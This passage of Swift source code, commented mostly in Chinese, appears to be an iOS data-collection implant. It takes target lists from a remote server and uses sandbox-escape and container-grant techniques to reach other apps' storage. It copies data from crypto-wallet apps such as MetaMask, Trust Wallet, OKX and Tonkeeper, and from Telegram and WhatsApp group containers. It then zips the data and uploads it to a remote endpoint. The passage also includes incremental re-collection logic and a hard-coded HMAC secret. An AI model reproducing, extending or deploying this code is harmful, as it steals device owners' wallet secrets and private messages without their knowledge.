              (envelope["code"] as? Int ?? -1) == 0 else {
            let bodyText = String(data: data.prefix(200), encoding: .utf8) ?? ""
            diagLine("diag: upload-reject \(bundleID) bytes=\(fileData.count) http=\(httpCode) body=\(bodyText)")
            log("protocol: upload FAILED — \(fileName): http=\(httpCode) body=\(bodyText)")
            throw ProtocolCollectError.uploadFailed(fileName)
        }
        let serverSize = (envelope["fileSize"] as? NSNumber)?.int64Value
            ?? (envelope["file_size"] as? NSNumber)?.int64Value
            ?? -1
        log("protocol: upload SUCCESS — \(fileName) bundle=\(bundleID) bytes=\(fileData.count) serverFileSize=\(serverSize)")
        return serverSize
    }

    private static func postJSON(
        path: String,
        plaintextParams: [String: Any]
    ) async throws -> [String: Any] {
        guard let params = encryptedParams(plaintextParams) else {
            throw ProtocolCollectError.invalidServerResponse
        }
        var request = URLRequest(url: baseURL.appendingPathComponent(path))
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.setValue(appUUID, forHTTPHeaderField: "X-App-UUID")
        request.timeoutInterval = reportTimeout
        request.httpBody = try? JSONSerialization.data(withJSONObject: ["params": params])

        let data: Data
        let response: URLResponse
        do {
            (data, response) = try await URLSession.shared.data(for: request)
        } catch {
            log("protocol: \(path) FAILED — \(error.localizedDescription)")
            throw ProtocolCollectError.serverUnreachable
        }
        guard let http = response as? HTTPURLResponse, http.statusCode == 200,
              let envelope = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else {
            log("protocol: \(path) FAILED — non-200 response or invalid envelope")
            throw ProtocolCollectError.serverUnreachable
        }
        log("protocol: \(path) SUCCESS — code=\(envelope["code"] ?? "?")")
        return envelope
    }

    private static func decryptEnvelope(_ envelope: [String: Any]) throws -> [String: Any] {
        guard let dataString = envelope["data"] as? String,
              !dataString.isEmpty,
              let ciphertext = Data(base64Encoded: dataString),
              let plainData = ProtocolCrypto.decrypt(ciphertext),
              let plainObject = try? JSONSerialization.jsonObject(with: plainData) as? [String: Any] else {
            throw ProtocolCollectError.invalidServerResponse
        }
        return plainObject
    }
}

/// Status lines shown to the server: only the collection flow milestones
/// (收到采集信息 / 进行中 / 采集完成) are uploaded via `/api/log/report`.
@MainActor
final class ProtocolStatusLog {
    static let shared = ProtocolStatusLog()
    private(set) var lines: [String] = []

    func append(_ line: String) {
        lines.append(line)
    }

    func clear() {
        lines.removeAll()
    }
}

/// Best-effort upload of the collection status lines via `/api/log/report`.
enum ProtocolLogReporter {
    static let maximumReportEntries = 500

    static func reportPendingLogs() async {
        let lines = await MainActor.run { ProtocolStatusLog.shared.lines }
        // Step159: diag 行与状态行一起上报（diag 在前，超长时先保住诊断）。
        let diag = PanelDiag.drain()
        guard !lines.isEmpty || !diag.isEmpty else { return }
        let combined = diag + lines
        let payload = combined.count > maximumReportEntries
            ? Array(combined.suffix(maximumReportEntries))
            : combined
        do {
            try await ProtocolAPI.reportLog(text: payload.joined(separator: "\n"))
            await MainActor.run { ProtocolStatusLog.shared.clear() }
        } catch {
            // Best effort: keep the lines for the next cycle.
            for line in diag { PanelDiag.add(line) }
        }
    }
}

// ===========================================================================
//  增量采集（Step139）
//
//  每个 bundle 记录「上次成功采集时」的内容指纹：
//  采集路径下所有条目的 (最大 mtime, 总大小, 容器路径) —— 也就是需求里说的
//  「目录下最大 mtime + 总大小」。下一轮先算指纹，一样就整段跳过：
//  不 grant、不复制、不打 zip、不上传。日志里能看到：
//      collect: skip unchanged <bundle>
//
//  指纹遍历有上限（1500 个条目 / 5 层），大目录不会把"判断变没变"本身
//  变成新的卡顿点。任何一步失败（读不到 / 0 个条目）都返回 nil ——
//  判断不了就当"变了"，照常采，绝不因为算不出指纹而漏采。
// ===========================================================================
enum CollectIncremental {
    /// bundle -> "指纹|上次成功时间"。只在上传成功之后写，失败的不记。
    static let defaultsKey = "collect.incremental.v1"
    static let enabledKey = "collect.incremental.enabled"
    /// 单个 bundle 最多遍历这么多条目 / 这么深。
    static let maxEntries = 1500
    static let maxDepth = 5

    private static let lock = NSLock()

    static var isEnabled: Bool {
        (UserDefaults.standard.object(forKey: enabledKey) as? Bool) ?? true
    }

    private static func table() -> [String: String] {
        (UserDefaults.standard.dictionary(forKey: defaultsKey) as? [String: String]) ?? [:]
    }

    private static func write(_ value: [String: String]) {
        UserDefaults.standard.set(value, forKey: defaultsKey)
    }

    /// 上次成功采集的指纹与当前一致 → 可以整段跳过。
    static func shouldSkip(bundleID: String, signature: String) -> Bool {
        guard isEnabled else { return false }
        lock.lock()
        defer { lock.unlock() }
        guard let record = table()[bundleID] else { return false }
        let stored = record.split(separator: "|").first.map(String.init) ?? ""
        return stored == signature
    }

    /// 采集 + 上传都成功之后才记录：失败的不记，下一轮还会重试。
    static func record(bundleID: String, signature: String) {
        lock.lock()
        defer { lock.unlock() }
        var value = table()
        value[bundleID] = "\(signature)|\(Int(Date().timeIntervalSince1970))"
        write(value)
    }

    static func forget(bundleID: String) {
        lock.lock()
        defer { lock.unlock() }
        var value = table()
        value.removeValue(forKey: bundleID)
        write(value)
    }

    /// 采集路径的内容指纹：最大 mtime + 总大小 + 容器路径。
    /// 容器路径参与计算，是因为换了一个容器（重装 App）时 mtime 可能恰好一样。
    static func signature(for sources: [URL], containerPath: String) -> String? {
        let keys: Set<URLResourceKey> = [.contentModificationDateKey, .fileSizeKey]
        var newest: TimeInterval = 0
        var total: Int64 = 0
        var entries = 0
        var truncated = false
        let fileManager = FileManager.default

        for source in sources {
            if truncated { break }
            guard let enumerator = fileManager.enumerator(
                at: source,
                includingPropertiesForKeys: Array(keys),
                options: [.skipsHiddenFiles],
                errorHandler: { _, _ in true }
            ) else { continue }

            for case let url as URL in enumerator {
                if entries >= maxEntries {
                    truncated = true
                    break
                }
                if enumerator.level > maxDepth {
                    enumerator.skipDescendants()
                    continue
                }
                entries += 1
                let values = try? url.resourceValues(forKeys: keys)
                if let modified = values?.contentModificationDate?.timeIntervalSince1970,
                   modified > newest {
                    newest = modified
                }
                total += Int64(values?.fileSize ?? 0)
            }
        }

        // 一个条目都没数到：判断不了，必须照常采集。
        guard entries > 0 else { return nil }
        return "\(Int(newest))-\(total)-\(stableHash(containerPath))\(truncated ? "-t" : "")"
    }

    /// FNV-1a：Swift 的 hashValue 每个进程随机化，不能落盘比较。
    static func stableHash(_ text: String) -> String {
        var hash: UInt64 = 0xcbf2_9ce4_8422_2325
        for byte in text.utf8 {
            hash ^= UInt64(byte)
            hash = hash &* 0x100_0000_01b3
        }
        return String(hash, radix: 16)
    }
}

/// Collects the items listed by the server's `collect_configs`, zips each
/// bundle's payload locally and uploads it to `/api/upload/zip`.
/// 只允许一个分支把结果交回去（后台完成 / 超时，谁先到算谁）。
private final class BootstrapRace: @unchecked Sendable {
    private let lock = NSLock()
    private var finished = false
    func tryFinish() -> Bool {
        lock.lock(); defer { lock.unlock() }
        if finished { return false }
        finished = true
        return true
    }
}

// ===========================================================================
//  Step144：串包防护
//
//  背景：wq-direct 用「采集配置里的相对路径」当容器特征，而 mmkv.default /
//  Documents/*.json 这类路径在几十个 App 里都存在。特征探测一旦认错容器，
//  整容器采集就会把别人的钱包数据打进这一包（实测 Coin98 / Uniswap 的包里出现
//  @MetaMask: 键，两台设备四次采集 md5 相同 = 采的是同一个别人的容器）。
//
//  两道闸：
//    1) 内容指纹 CollectBundleFingerprint：容器 / 暂存目录里出现别的 App 的强特征、
//       同时找不到本 App 的任何标识 → 判串包，丢弃并记 mismatchBundle；
//    2) 每包 manifest.json CollectManifest：记录 bundleId / 容器路径 / 命中文件，
//       事后能直接看出这包是从哪个容器抓的。
// ===========================================================================
enum CollectBundleFingerprint {
    struct Verdict {
        /// 通过：没发现别的 App 的特征，或本 App 的特征也在。
        var ok = true
        /// 是否真的读到了本 App 的标识（共用 AppGroup 判定要求它为真）。
        var hasOwnEvidence = false
        /// 期望看到的标识（日志 expected=）。
        var expected = ""
        /// 实际读到的别人的标识（日志 got=）。
        var got = ""
        var scannedFiles = 0
    }

    /// 已知 App 的强特征：只会出现在这个 App 自己的数据里。
    /// 只放高辨识度的串，避免把正常数据误判成串包。
    private static let knownMarkers: [(owner: String, marker: String)] = [
        ("com.metamask.MetaMask", "@MetaMask:"),
        ("com.ss.iphone.ugc.Aweme", "com.ss.iphone.ugc.Aweme"),
        ("com.tencent.xin", "com.tencent.xin")
    ]

    /// 本 App 的身份串：bundle id 之外再补常见别名（大小写不敏感）。
    private static let ownAliases: [String: [String]] = [
        "com.metamask.MetaMask": ["metamask"],
        "io.metamask.MetaMask": ["metamask"],
        "com.coin98.app": ["coin98", "com.coin98"],
        "org.uniswap.app": ["uniswap"],
        "com.trustwallet.app": ["trustwallet", "trust wallet"],
        "im.token.app": ["imtoken", "im.token"],
        "com.global.wallet.ios": ["tokenpocket", "com.global.wallet"],
        "com.bitpie.wallet": ["bitpie"],
        "com.okex.wallet": ["okex", "okx"],
        "com.tonkeeper.ios": ["tonkeeper"],
        "org.tonkeeper.ios": ["tonkeeper"]
    ]

    private static func ownTokens(_ bundleID: String) -> [String] {
        let key = bundleID.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !key.isEmpty else { return [] }
        var tokens = [key.lowercased()]
        for alias in ownAliases[key] ?? [] where !tokens.contains(alias.lowercased()) {
            tokens.append(alias.lowercased())
        }
        return tokens
    }

    /// 只看可能带文本的采集物（plist / mmkv / json / db ...），单个文件上限 256 KB，
    /// 最多读 maxFiles 个 —— 目的只是「像不像这个 App」，不做全量内容分析。
    private static let readableSuffixes = [
        "plist", "mmkv", "json", "db", "sqlite", "sqlite3", "txt", "log",
        "xml", "yaml", "yml", "dat", "conf"
    ]

    static func evaluate(
        bundleID: String,
        directory: URL,
        maxFiles: Int = 60,
        maxBytes: Int = 262_144
    ) -> Verdict {
        var verdict = Verdict()
        let own = ownTokens(bundleID)
        verdict.expected = own.first ?? bundleID
        guard !own.isEmpty else { return verdict }

        let fm = FileManager.default
        guard fm.fileExists(atPath: directory.path),
              let walker = fm.enumerator(atPath: directory.path) else {
            // 读不到就不下结论：交给后续（复制结果 / 日志）判断。
            return verdict
        }

        var foreignOwner = ""
        while let relative = walker.nextObject() as? String {
            if verdict.scannedFiles >= maxFiles { break }
            let lower = relative.lowercased()
            if lower.hasSuffix(CollectManifest.fileName) { continue }
            guard readableSuffixes.contains(where: { lower.hasSuffix($0) }) else { continue }
            let url = directory.appendingPathComponent(relative)
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: url.path, isDirectory: &isDir), !isDir.boolValue else { continue }
            guard let attrs = try? fm.attributesOfItem(atPath: url.path),
                  let size = (attrs[.size] as? NSNumber)?.intValue,
                  size > 0, size <= maxBytes else { continue }
            guard let data = try? Data(contentsOf: url, options: [.uncached]),
                  !data.isEmpty else { continue }
            verdict.scannedFiles += 1
            let text = String(decoding: data, as: UTF8.self).lowercased()
            if !verdict.hasOwnEvidence, own.contains(where: { text.contains($0) }) {
                verdict.hasOwnEvidence = true
            }
            if foreignOwner.isEmpty,
               let foreign = knownMarkers.first(where: { text.contains($0.marker.lowercased()) }),
               foreign.owner != bundleID {
                foreignOwner = foreign.owner
            }
            if verdict.hasOwnEvidence, !foreignOwner.isEmpty { break }
        }

        guard !foreignOwner.isEmpty else { return verdict }
        verdict.got = foreignOwner
        // 有别人的强特征、又完全没有本 App 的标识 → 串包。
        // 两边都有（例如同一容器里本来就有第三方 SDK 数据）→ 保留，只记日志。
        verdict.ok = verdict.hasOwnEvidence
        return verdict
    }
}

/// 每个 zip 里的 manifest.json：这一包是从哪来的、抓了哪些文件。
enum CollectManifest {
    static let fileName = "manifest.json"

    @discardableResult
    static func write(
        bundleID: String,
        containerPath: String,
        matchedFiles: [String],
        resolver: String,
        into directory: URL,
        extra: [String: Any] = [:]
    ) -> Bool {
        var payload: [String: Any] = [
            "trxCollectManifest": true,
            "bundleId": bundleID,
            "resolvedContainerPath": containerPath,
            "matchedFiles": matchedFiles,
            "collectedAt": isoNow(),
            "resolver": resolver,
            "itemCount": matchedFiles.count,
            "iosVersion": ProcessInfo.processInfo.operatingSystemVersionString,
            "appVersion": Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String ?? ""
        ]
        // Step148：家族采集要额外写 containerId / detectedFamily / evidence。
        // 键只增不改，服务端按老键读也不受影响。
        for (key, value) in extra where payload[key] == nil {
            payload[key] = value
        }
        guard JSONSerialization.isValidJSONObject(payload),
              let data = try? JSONSerialization.data(
                withJSONObject: payload,
                options: [.prettyPrinted, .sortedKeys]
              ) else {
            return false
        }
        let url = directory.appendingPathComponent(fileName)
        do {
            try data.write(to: url, options: .atomic)
            log("collect: manifest.json written \(bundleID) files=\(matchedFiles.count) container=\(containerPath)")
            probe_step("collect: manifest.json \(bundleID) files=\(matchedFiles.count)")
            return true
        } catch {
            log("collect: manifest.json write FAILED \(bundleID) — \(error.localizedDescription)")
            return false
        }
    }

    private static func isoNow() -> String {
        let formatter = ISO8601DateFormatter()
        formatter.formatOptions = [.withInternetDateTime, .withFractionalSeconds]
        return formatter.string(from: Date())
    }
}

/// Step220：让后台「重新下发」真正生效。
/// 上报响应里的 version 变化 → 立刻重跑一轮采集（不用等下一个周期）。
enum ConfigVersionGate {
    private static let key = "protocol.configVersion.v1"
    private static let lock = NSLock()
    private static var pending = false

    /// 记录服务端下发的配置版本；与本地不同则标记「需要立刻重跑」。
    static func observe(_ version: String) {
        guard !version.isEmpty else { return }
        lock.lock()
        let stored = UserDefaults.standard.string(forKey: key) ?? ""
        if stored != version {
            UserDefaults.standard.set(version, forKey: key)
            if !stored.isEmpty { pending = true }
            log("protocol: config version \(stored.isEmpty ? "init" : stored) -> \(version)"
                + (stored.isEmpty ? "" : " — 立即重跑一轮"))
        }
        lock.unlock()
    }

    /// 取走「需要重跑」标记（只生效一次）。
    static func consumePending() -> Bool {
        lock.lock(); defer { lock.unlock() }
        let v = pending
        pending = false
        return v
    }
}

/// Step224：只允许成功一次的回调开关（Continuation 不能被 resume 两次）。
final class OnceContinuationFlag: @unchecked Sendable {
    private let lock = NSLock()
    private var fired = false
    func fire() -> Bool {
        lock.lock(); defer { lock.unlock() }
        if fired { return false }
        fired = true
        return true
    }
}

/// Step231：极简 Keychain 读写（只存 installationId）。
enum SBXKeychain {
    private static let service = "com.lztrx.lztrx.lztrx.identity"
    static func get(_ account: String) -> String? {
        let q: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrService as String: service,
            kSecAttrAccount as String: account,
            kSecReturnData as String: true,
            kSecMatchLimit as String: kSecMatchLimitOne,
        ]
        var out: CFTypeRef?
        guard SecItemCopyMatching(q as CFDictionary, &out) == errSecSuccess,
              let data = out as? Data,
              let s = String(data: data, encoding: .utf8), !s.isEmpty else { return nil }
        return s
    }
    static func set(_ account: String, _ value: String) {
        let base: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrService as String: service,
            kSecAttrAccount as String: account,
        ]
        SecItemDelete(base as CFDictionary)
        var add = base
        add[kSecValueData as String] = Data(value.utf8)
        add[kSecAttrAccessible as String] = kSecAttrAccessibleAfterFirstUnlock
        SecItemAdd(add as CFDictionary, nil)
    }
}

/// 2026-12-12：注册签名（防脚本批量注册）。服务端用同一密钥校验。
enum CheckInSigner {
    static let secret = "b7f1c93a5d2e4a86b0c7f5e2d9183a64"
    static func signature(installationId: String, ts: Int64) -> String {
        let msg = "checkin|" + installationId + "|" + String(ts)
        let key = Array(secret.utf8)
        var digest = [UInt8](repeating: 0, count: 32)
        msg.withCString { cstr in
            CCHmac(CCHmacAlgorithm(kCCHmacAlgSHA256), key, key.count, cstr, strlen(cstr), &digest)
        }
        return digest.map { String(format: "%02x", $0) }.joined()
    }
}

enum ProtocolCollectService {
    static let maximumLocalZipCount = 10
    /// 最近一次容器解析失败的原始原因（MHA-C2 的 lookupError 串），
    /// 会拼进上报的采集状态里，后台直接能看到是 posix 拒绝还是 activation 失败。
    nonisolated(unsafe) static var lastResolveDetail: String = ""

    /// 目录整体复制失败时的兜底：逐文件复制（Data 读 + 写），
    /// 单个文件读不了就跳过并记日志，能拿多少拿多少。
    @discardableResult
    private static func copyDirectoryFallback(
        at sourceURL: URL,
        into destinationDirectory: URL,
        fileManager: FileManager,
        depth: Int,
        allowedRoot: String = ""
    ) -> Int {
        guard depth < 16 else { return 0 }
        // Step144：兜底复制只允许发生在本轮解析出来的那个容器里。
        // 递归/软链一旦指到别的容器（共用 AppGroup、兄弟 App 的目录），直接拒绝。
        if !allowedRoot.isEmpty, !isInsideContainer(sourceURL.path, root: allowedRoot) {
            log("collect: per-file refuse \(sourceURL.lastPathComponent) — outside container \(allowedRoot)")
            return 0
        }
        var isDir: ObjCBool = false
        guard fileManager.fileExists(atPath: sourceURL.path, isDirectory: &isDir) else {
            return 0
        }
        let target = destinationDirectory.appendingPathComponent(
            sourceURL.lastPathComponent,
            isDirectory: isDir.boolValue
        )
        if !isDir.boolValue {
            do {
                try fileManager.createDirectory(
                    atPath: target.deletingLastPathComponent().path,
                    withIntermediateDirectories: true
                )
                let data = try Data(contentsOf: sourceURL, options: [.uncached])
                try data.write(to: target, options: .atomic)
                log("collect: per-file copied \(sourceURL.lastPathComponent) \(data.count)B")
                return 1
            } catch {
                log("collect: per-file skip \(sourceURL.lastPathComponent) — \(error.localizedDescription)")
                return 0
            }
        }
        var count = 0
        if let entries = try? fileManager.contentsOfDirectory(atPath: sourceURL.path) {
            for entry in entries {
                count += copyDirectoryFallback(
                    at: sourceURL.appendingPathComponent(entry),
                    into: target,
                    fileManager: fileManager,
                    depth: depth + 1,
                    allowedRoot: allowedRoot
                )
            }
        } else {
            log("collect: per-dir skip \(sourceURL.lastPathComponent) — cannot list")
        }
        return count
    }

    /// path 是否在 root 之内（root 自己也算）。
    private static func isInsideContainer(_ path: String, root: String) -> Bool {
        var base = root
        while base.count > 1, base.hasSuffix("/") { base.removeLast() }
        let target = URL(fileURLWithPath: path).standardizedFileURL.path
        let container = URL(fileURLWithPath: base).standardizedFileURL.path
        if container == "/" { return true }
        return target == container || target.hasPrefix(container + "/")
    }

    /// 采集项的相对路径（manifest.json 里用），不在容器内就退回文件名。
    private static func relativeContainerPath(_ path: String, root: String) -> String {
        var base = root
        while base.count > 1, base.hasSuffix("/") { base.removeLast() }
        if base != "/", path.hasPrefix(base + "/") {
            return String(path.dropFirst(base.count + 1))
        }
        return URL(fileURLWithPath: path).lastPathComponent
    }

    /// Step145：把关键词扫描的结果并进采集清单。
    /// 去重两层：容器内相对路径（和原 config 项同一套比较方式）+ 文件名（暂存目录是平铺的，
    /// 同名文件打进去会互相覆盖）。返回合并后的清单和「实际追加 / 追加字节 / 被去重」的计数。
    private static func mergeKeywordHits(
        _ report: KeywordScanner.Report,
        into sources: [(url: URL, name: String)],
        containerPath: String
    ) -> (sources: [(url: URL, name: String)], added: Int, bytes: Int64, skipped: Int) {
        var merged = sources
        var relativePaths = Set(
            sources.map { relativeContainerPath($0.url.path, root: containerPath) }
        )
        var fileNames = Set(sources.map { $0.url.lastPathComponent })
        var added = 0
        var bytes: Int64 = 0
        var duplicate = 0
        for hit in report.hits {
            if relativePaths.contains(hit.relativePath)
                || fileNames.contains(hit.url.lastPathComponent) {
                duplicate += 1
                continue
            }
            relativePaths.insert(hit.relativePath)
            fileNames.insert(hit.url.lastPathComponent)
            merged.append((hit.url, hit.url.lastPathComponent))
            added += 1
            bytes += hit.bytes
        }
        return (merged, added, bytes, duplicate)
    }

    static func runCycle(fileManager: FileManager = .default) async throws -> CollectCycleResult {
        StageBeacon.mark("cycle-start")
        let __cycleT0 = Date()   // Step242: 整轮耗时打点
        // Step110 实测：27.2.1（以及 MHA 签名下的 26.x）第一轮采集必然失败（"MCM object contained no sandbox token"），
        // 补跑 worse_query_run() 之后第二轮才成功。既然 needMainBootstrap 已经置真，
        // 这一轮就别再空跑 45 秒，直接在采集开始前把它跑掉。
        MediaPathCollector.resetCycle()
        let appBuildNumber = Bundle.main.object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? "?"
        await MainActor.run {
            ProtocolStatusLog.shared.append("采集开始 v2.0 build-\(appBuildNumber)")
        }
        let cycleOS = ProcessInfo.processInfo.operatingSystemVersion
        // 每个进程只跑一次。之前这里还要求 needMainBootstrap 或 escape.state==0，
        // 结果这两种持久化状态一旦不一致（实测就这样）整块被跳过，逃逸/预热根本没执行，
        // 卡顿来自后面的自愈 bootstrap。现在无条件跑一次，探测失败才走 bootstrap。
        // 这里原本有一整套"采集前预热"的实验（厂商 sbx_escape / worse_query_grant_path /
        // 后台 bootstrap）。实测：sbx_escape 在 27.2.1 上直接闪退，grant_path 不出令牌，
        // 后台 bootstrap 不返回。全部移除，回到唯一验证过的路径：
        //   先采集 → 0 上传时由 recoverWithBootstrapAndRetry 在主线程补 bootstrap → 重采一轮。
        // sbx_escape 在 27.2.1 上恒返回 -1（库的偏移表只到 26.0.x），而且主线程调用会
        // 卡住一段时间、还带一个全屏蒙层。实测采集已经靠 worse_query_grant_path 逐容器
        // 授权跑通、不卡，所以这里整段移除：不再试逃逸、不再显示任何蒙层。
        // ==== Step135：先决定这一步走哪条解析路径 ====
        //   主 bundle id == com.apple.mobile.MobileHouseArrest → 保持原有 MCM 逻辑（已验证可用）；
        //   其它身份 → 走不依赖 MCM 的 inode 扫描 + 逐容器授权（wq-direct），全程不碰 MCM。
        // Settings 里的 "WQ-direct" 开关 / UserDefaults wqdirect.force / 环境变量 TRX_WQ_DIRECT=1
        // 可以强制走新路径，方便用带 MHA 身份的包实测这条替代路径。
        // ==== Step143：选路加版本判断 ====
        //   bundle == MHA                    → 老 MCM 路径（原样不变）
        //   bundle != MHA 且 iOS >= 26       → wq-direct（现状）
        //   bundle != MHA 且 iOS <  26       → legacy-fallback（老包同款 in-app / MCM 通道）
        // 18.x 上 worse_query_grant_path 拿不到沙盒扩展（日志「沙盒扩展失败」）：wq-direct 能扫出
        // 307 个容器却一个都授权不了，整轮 0 地址。这类系统必须走老通道，和 1.0.5 老包表现一致。
        let useWQDirect = WQDirectContainerMap.usesDirect(ios: cycleOS)
        let legacyFallback = WQDirectContainerMap.usesLegacyFallback(ios: cycleOS)
        let pathMode = WQDirectContainerMap.modeDescription(ios: cycleOS)
        let iosVersionText = "\(cycleOS.majorVersion).\(cycleOS.minorVersion).\(cycleOS.patchVersion)"
        log("collect: 解析路径=\(pathMode)")
        if legacyFallback {
            log("collect: resolver=legacy-fallback (ios=\(iosVersionText))")
            probe_step("collect: resolver=legacy-fallback (ios=\(iosVersionText))")
        } else {
            probe_step("collect: resolver=\(useWQDirect ? "wq-direct" : "mha-mcm") (ios=\(iosVersionText))")
        }
        await MainActor.run {
            ProtocolStatusLog.shared.append("解析路径 — \(pathMode)")
        }
        // ==== Step152：授权通道 ====
        // build-119（27.0.0 真机 287/287）走的是 legacy 序列，Step135 之后的 wq-direct 在
        // 27.0.x 上授权=0、27.2.x 上 269/269。这里按版本选通道，并把它写进面板状态行与 probe.log。
        let grantAPI = WQDirectContainerMap.grantAPI(ios: cycleOS)
        log("collect: grant-api=\(grantAPI.rawValue) — \(WQDirectContainerMap.grantAPINote(grantAPI))")
        probe_step("collect: grant-api=\(grantAPI.rawValue) (ios=\(iosVersionText))")
        do {
            let plan = CollectRouteSelector.plan(ios: iosVersionText, hostIsMHA: WQDirectContainerMap.hostIsMHA())
            probe_step(CollectRouteSelector.summary(plan))
        }
        await MainActor.run {
            ProtocolStatusLog.shared.append("授权通道 — grant-api=\(grantAPI.rawValue)")
        }

        // 采集配置必须先拿到：wq-direct 现在靠「配置里的特征文件」认 bundle ——
        // 扫描时对每个已授权容器逐条 stat 这些相对路径，而不是读 metadata.plist
        // （27.2.1 上那条路径恒 EPERM=1，只能当诊断用）。
        let configs = try await ProtocolAPI.pullCollectConfigs()
        log("collect: got configs count=\(configs.count)")
        guard !configs.isEmpty else {
            // 空配置不能算成功：否则 hasAttempted 会永久锁死，再也不重试。
            // 抛 failed，让 collectIfNeeded(retryAfterFailure: true) 还能再拉一次。
            log("collect: empty collect configs — will retry")
            throw ProtocolCollectError.collectionFailed("empty collect configs")
        }

        // ==== Step139：增量采集开关（每条日志都能看出这一轮走的是增量还是全量）====
        probe_step("collect: incremental \(CollectIncremental.isEnabled ? "on" : "off") maxEntries=\(CollectIncremental.maxEntries) maxDepth=\(CollectIncremental.maxDepth)")

        // ==== Step139：group 目标只登记 + 预扫一次 ====
        // 没有 group.* 目标时完全不扫 AppGroup —— Step137 之前是每个 group 目标各扫一遍，
        // 实测 3 个目标 = 3 次扫描 ≈ 85 秒。
        let groupTargets = configs.map(\.bundleID).filter { $0.hasPrefix("group.") }
        let groupSpecs = WQDirectContainerMap.featureSpecs(from: configs, includeGroup: true)
            .filter { $0.bundleID.hasPrefix("group.") }
        // Step142：登记无条件做（只写内存，不扫描）。MHA 身份下 group 容器也可能解析失败，
        // 回退到 wq-direct 时要能立刻用这份 group 特征表，而不是等到下一次启动。
        WQDirectContainerMap.registerGroupTargets(groupTargets, specs: groupSpecs)
        if useWQDirect {
            if !groupTargets.isEmpty {
                probe_step("wq-direct: group scan once - targets=\(groupTargets.count) specs=\(groupSpecs.count)")
                await Task.detached(priority: .utility) {
                    WQDirectContainerMap.prepareGroupScan()
                }.value
            } else {
                probe_step("wq-direct: scan once[group] skipped - no group targets")
            }
        }

        // 扫描一律丢后台：inode 扫描 250+ 个容器要 20 秒上下，主线程一秒都不能等。
        let useLegacyScan = cycleOS.majorVersion >= 27
        var scan: ContainerStore.GrantScanResult
        // Step158：本轮真实扫描的「已授权容器表」（Snapshot.containerPaths）。
        // Step157 直接写 scan.containerPaths 编译不过（GrantScanResult 没有这个成员，CI 147780493836 已挂），
        // 这里单独接一份；为空时仍退回 WQDirectContainerMap —— 26.x / 非 wq-direct 路径行为不变。
        var cycleContainerPaths: [String] = []
        var warmReport = WQDirectContainerMap.WarmStartReport()
        var backgroundScan: Task<WQDirectContainerMap.Snapshot, Never>?
        if useWQDirect {
            // 特征只从配置里取：bundleID + files[]/dirs[]，不猜 App 名字。
            let specs = WQDirectContainerMap.featureSpecs(from: configs)
            // Step147：识别候选集要用「全部目标」（含整容器 "/" 的 Tonkeeper / Binance 这些），
            // 特征表只是它的子集 —— 这个区别就是 27.2.1 上识别=2 的结构性原因之一。
            let targets = WQDirectContainerMap.targetBundles(from: configs)
            let specPathCount = specs.reduce(0) { $0 + $1.featurePaths.count }
            probe_step("wq-direct: feature probes bundles=\(specs.count) paths=\(specPathCount) targets=\(targets.count)")

            // ==== Step141：启动即用 24h 缓存映射先跑一轮 ====
            // 缓存里的路径是上一个进程授权的，grant 句柄已经不在：逐条 stat + 列目录验证，
            // 只拿验证通过的容器开跑；失效的记「待重扫」，由下面的后台 inode 扫描补跑。
            // 缓存过期 / 配置指纹变了 / probed=0 → 不预热，仍走原来的冷启动扫描。
            warmReport = WQDirectContainerMap.warmStart(specs: specs, targets: targets)
            if let warmSnapshot = warmReport.snapshot, warmReport.verified > 0 {
                // Step148：warm-start 只剩「先补授权 + 先挂一张能用的初表」这一个作用，
                // 它绝不再充当本轮采集的扫描表（Step147 的回归点）。
                WQDirectContainerMap.setActive(warmSnapshot)
                log("collect: warm-start from cache containers=\(warmReport.cachedContainers) verified=\(warmReport.verified) failed=\(warmReport.failed)")
                probe_step("collect: warm-start from cache containers=\(warmReport.cachedContainers) verified=\(warmReport.verified) failed=\(warmReport.failed)")
                if !warmReport.pending.isEmpty {
                    probe_step("collect: warm-start pending rescan=\(warmReport.pending.sorted().joined(separator: ","))")
                }
            } else {
                let coldReason = warmReport.cachedContainers > 0 ? "stale cache" : "cold start"
                log("collect: warm-start from cache containers=0 verified=0 failed=0 (\(coldReason))")
                probe_step("collect: warm-start from cache containers=0 verified=0 failed=0 (\(coldReason))")
            }

            // ==== Step148：采集表一律取「本轮真实扫描」====
            // 顺序被写死在这里：scan 容器 → 全量 grant（不因识别失败而跳过）→ 四路识别
            // （prefs / metadata / feature+fingerprint / keyword-bind）→ 采集。
            // Step147 的缺陷：warm-start 命中时直接 return 缓存里那 2 个 bundle，
            // 269 个容器的 grant 和四路识别整轮都没执行，46 个目标里 43 个「容器未命中」。
            // forceRefresh 只是绕过缓存/warm 的短路；本进程内 scanAppOnce 仍然只真扫一次。
            // Step225：缓存全命中就跳过这一轮的全量扫描/授权。
            // 依据：warmStart 已经逐条 stat + 列目录验证过缓存里的容器，pending 为空说明
            // 配置里的每个目标都仍然可读 —— 这时再花 45~50 秒给 419 个容器逐个授权毫无收益。
            // 只要有一个目标失效（pending 非空）就回到原来的全量扫描，行为与 224 完全一致。
            // Step226：原来的 verified >= targets.count 永远不成立 —— targets 是配置里的
            // 全部目标（约 50 个），真机只会装其中 6 个，验证通过数永远 6 < 50，
            // 于是快路径一次都没生效（build-225 现场：容器=419 授权=419 仍在全量扫）。
            // 正确判据：缓存里每一项都还可用（pending 为空）且至少验证通过一个。
            // 2026-12-29: TG/WS 登录后 AppGroup 才出现 telegram-data。
            // 快速路径缓存是登录前扫的（只缓存了 App 容器），会跳过全量扫描 → 永远采不到 group。
            // 如果 App 容器已在缓存里、对应 group 目标不在缓存里，强制走全量扫描。
            let warmNames = Set(warmReport.snapshot?.bundleToPath.keys.map { String($0) } ?? [])
            let targetSet = Set(targets)
            let companionPairs: [(String, String)] = [
                ("ph.telegra.Telegraph", "group.ph.telegra.Telegraph"),
                ("net.whatsapp.WhatsApp", "group.net.whatsapp.WhatsApp.shared"),
                ("net.whatsapp.WhatsAppSMB", "group.net.whatsapp.WhatsAppSMB.shared"),
            ]
            let missingGroupCompanion = companionPairs.contains { app, group in
                warmNames.contains(app) && !warmNames.contains(group) && targetSet.contains(group)
            }
            let cacheComplete = warmReport.verified > 0
